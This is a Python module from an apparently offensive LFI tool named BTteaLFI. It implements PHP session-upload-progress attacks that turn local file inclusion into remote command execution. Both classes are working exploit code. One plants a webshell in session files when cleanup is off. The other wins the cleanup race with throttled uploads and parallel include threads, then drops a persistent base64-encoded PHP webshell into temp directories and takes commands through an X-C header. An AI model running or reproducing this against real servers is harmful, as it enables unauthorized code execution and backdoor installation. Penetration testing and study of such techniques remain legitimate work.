# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import socket
import base64
import time
import threading
from lib.connection import SSL_CONTEXT, create_socket
from lib.logger import random_string
from lib.os_shell.base import BaseRceHandler


class SessionNoCleanupHandler(BaseRceHandler):
    """OS-shell via session upload progress when cleanup is Off.

    When ``session.upload_progress.cleanup`` is Off, the PHP code
    written to the session file persists after the upload finishes.
    We write a webshell once and then include the session file for
    every command.
    """

    UPLOAD_SIZE = 200000

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        extra = self.finding.extra
        self._save_path = extra.get(
            'session_save_path', '/tmp').replace('\\', '/')
        self._progress_name = extra.get(
            'progress_name', 'PHP_SESSION_UPLOAD_PROGRESS')
        self._session_id = None
        self._session_file = None

    def setup(self):
        if self.config.suffix_ext:
            self.logger.debug(
                "session no-cleanup handler: session files have no "
                f"extension, include() appends '{self.config.suffix_ext}'")
            return False

        for func_name in self._get_available_exec_funcs():
            self._session_id = 'bttealfi' + random_string()
            self._session_file = self._lfi_path(
                f'{self._save_path}/sess_{self._session_id}')

            php_code = self._php_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name, '$_SERVER["HTTP_X_C"]')

            if not self._upload_session(php_code):
                continue

            test_marker = random_string()
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'session no-cleanup using {func_name}()',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: session test failed')

        self._session_file = None
        return False

    def execute(self, cmd):
        if not self._session_file:
            return None
        resp = self._send_lfi(
            self._session_file,
            extra_headers={'X-C': cmd})
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _upload_session(self, php_code):
        cfg = self.config
        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        large_data = 'B' * self.UPLOAD_SIZE

        body = (
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; '
            f'name="{self._progress_name}"\r\n'
            f'\r\n'
            f'{php_code}\r\n'
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="upload.bin"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{large_data}\r\n'
            f'--{boundary}--\r\n'
        )
        body_bytes = body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={self._session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        req = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; "
            f"boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )

        try:
            conn = create_socket(
                target.domain, target.port,
                timeout=cfg.timeout,
                target_is_ssl=(target.protocol == 'https'))
            if target.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=target.domain)
            try:
                conn.sendall(req.encode() + body_bytes)
                while conn.recv(4096):
                    pass
            finally:
                conn.close()
            return True
        except (OSError, socket.timeout):
            return False


class SessionRaceHandler(BaseRceHandler):
    """OS-shell via session upload progress race condition.

    When ``session.upload_progress.cleanup`` is On (default), the
    session data is removed after the upload finishes.  Instead of
    re-racing for every command, we race ONCE during setup to write
    a persistent webshell to disk via ``file_put_contents()``, then
    include that webshell for all subsequent commands.
    """

    UPLOAD_SIZE = 200000
    CHUNK_SIZE = 512
    CHUNK_DELAY = 0.005
    LFI_THREADS = 15
    MAX_RACE_ATTEMPTS = 50
    RTT_THRESHOLD = 0.010

    SHELL_DIRS_LINUX = ['/tmp', '/dev/shm', '/var/tmp']
    SHELL_DIRS_WINDOWS = ['C:/Windows/Temp', 'C:/xampp/tmp',
                          'C:/wamp/tmp', 'C:/wamp64/tmp']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        extra = self.finding.extra
        self._save_path = extra.get(
            'session_save_path', '/tmp').replace('\\', '/')
        self._progress_name = extra.get(
            'progress_name', 'PHP_SESSION_UPLOAD_PROGRESS')
        self._session_id = 'bttealfi' + random_string()
        self._session_file = self._lfi_path(
            f'{self._save_path}/sess_{self._session_id}')
        self._shell_name = f'bttea_os_{random_string()}.php'
        self._shell_path = None
        self._fast_network = False

    def setup(self):
        if self.config.suffix_ext:
            self.logger.debug(
                "session race handler: session files have no "
                f"extension, include() appends '{self.config.suffix_ext}'")
            return False

        target = self.config.target.parsed_url
        try:
            start = time.monotonic()
            conn = create_socket(
                target.domain, target.port, timeout=5,
                target_is_ssl=(target.protocol == 'https'))
            rtt = time.monotonic() - start
            conn.close()
            self._fast_network = rtt < self.RTT_THRESHOLD
            self.logger.debug(
                f"network RTT: {rtt*1000:.1f}ms "
                f"({'fast — adaptive mode' if self._fast_network else 'normal mode'})")
        except (OSError, socket.timeout):
            pass

        if self.config.tmp_dir:
            shell_dirs = [self.config.tmp_dir]
        else:
            if self.config.os_type == 'windows':
                shell_dirs = list(self.SHELL_DIRS_WINDOWS)
            else:
                shell_dirs = list(self.SHELL_DIRS_LINUX)
            if self._save_path in shell_dirs:
                shell_dirs.remove(self._save_path)
            shell_dirs.insert(0, self._save_path)

        for func_name in self._get_available_exec_funcs():
            webshell_code = self._php_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name, '$_SERVER["HTTP_X_C"]')
            webshell_b64 = base64.b64encode(
                webshell_code.encode()).decode()

            setup_marker = random_string()

            for shell_dir in shell_dirs:
                self._session_id = 'bttealfi' + random_string()
                self._session_file = self._lfi_path(
                    f'{self._save_path}/sess_{self._session_id}')
                self._shell_name = (
                    f'bttea_os_{random_string()}.php')
                shell_path = f'{shell_dir}/{self._shell_name}'
                self.logger.debug(
                    f"writing webshell to {shell_path} via "
                    f"session race ({func_name})")

                dropper = (
                    f'<?php '
                    f'file_put_contents("{shell_path}",'
                    f'base64_decode("{webshell_b64}"));'
                    f'echo "{setup_marker}";'
                    f'?>')

                won = self._race_to_include(
                    dropper, setup_marker)
                if won == 'Q':
                    return False
                if won == 'read_only':
                    self.logger.info(
                        "session upload progress: target reads "
                        "file content but does not execute PHP "
                        "code (file_get_contents, not include)")
                    return False
                if not won:
                    continue

                self._shell_real_path = shell_path
                self._shell_path = self._lfi_path(shell_path)
                test_marker = random_string()
                output = self.execute(f'echo {test_marker}')
                if output and test_marker in output:
                    self._exec_func = func_name
                    self.logger.info(
                        f"session race webshell using "
                        f"{func_name}()", bold=True)
                    self._won_attempt = won
                    return True
                self._shell_path = None
                self._shell_real_path = None

        self.logger.debug(
            "failed to write persistent webshell via "
            "session race")
        return False

    def cleanup(self):
        if self._shell_real_path:
            self.logger.debug(
                f"removing webshell at {self._shell_real_path}")
            self.execute(f'rm -f {self._shell_real_path}')

    def execute(self, cmd):
        if not self._shell_path:
            return None
        resp = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': cmd})
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _race_to_include(self, php_code, marker):
        read_only_flag = threading.Event()
        for attempt in range(1, self.MAX_RACE_ATTEMPTS + 1):
            result = self._race_once(
                php_code, marker, read_only_flag)
            if result == 'Q':
                return 'Q'
            if read_only_flag.is_set():
                return 'read_only'
            if result:
                self.logger.debug(
                    f"session race won on attempt {attempt}")
                return attempt
        return False

    def _race_once(self, php_code, marker,
                    read_only_flag=None):
        cfg = self.config
        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        large_data = 'B' * self.UPLOAD_SIZE

        body = (
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; '
            f'name="{self._progress_name}"\r\n'
            f'\r\n'
            f'{php_code}\r\n'
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="upload.bin"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{large_data}\r\n'
            f'--{boundary}--\r\n'
        )
        body_bytes = body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={self._session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        header = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; "
            f"boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        header_bytes = header.encode()

        upload_started = threading.Event()
        upload_done = threading.Event()
        chunk_delay = 0.02

        def upload_worker():
            try:
                conn = create_socket(
                    target.domain, target.port,
                    timeout=cfg.timeout + 10,
                    target_is_ssl=(target.protocol == 'https'))
                conn.setsockopt(socket.IPPROTO_TCP,
                                socket.TCP_NODELAY, 1)
                try:
                    conn.setsockopt(socket.SOL_SOCKET,
                                    socket.SO_SNDBUF, 1024)
                except OSError:
                    pass
                if target.protocol == 'https':
                    conn = SSL_CONTEXT.wrap_socket(
                        conn, server_hostname=target.domain)
                try:
                    conn.sendall(header_bytes)
                    upload_started.set()
                    for i in range(0, len(body_bytes),
                                   self.CHUNK_SIZE):
                        end = i + self.CHUNK_SIZE
                        conn.sendall(body_bytes[i:end])
                        time.sleep(chunk_delay)
                    while True:
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                finally:
                    conn.close()
            except (OSError, socket.timeout):
                upload_started.set()
            finally:
                upload_done.set()

        t = threading.Thread(target=upload_worker, daemon=True)
        t.start()
        upload_started.wait(timeout=3)

        time.sleep(0.3)

        result = self._parallel_include(
            marker, php_code, read_only_flag,
            stop_event=upload_done, loop=True)
        upload_done.wait(timeout=5)
        return result

    def _parallel_include(self, marker, php_code='',
                           read_only_flag=None,
                           stop_event=None, loop=False):
        found = threading.Event()
        php_tag = php_code if php_code else ''

        def lfi_worker():
            while True:
                if found.is_set():
                    return
                try:
                    resp = self._send_lfi(
                        self._session_file, silent=True)
                    if resp == 'Q':
                        return
                    if (resp and resp != ''
                            and marker in resp.body):
                        if php_tag and php_tag in resp.body:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        found.set()
                        return
                except Exception:
                    pass
                if not loop:
                    return
                if stop_event and stop_event.is_set():
                    return

        threads = []
        for _ in range(self.LFI_THREADS):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=self.config.timeout + 5)

        return found.is_set()
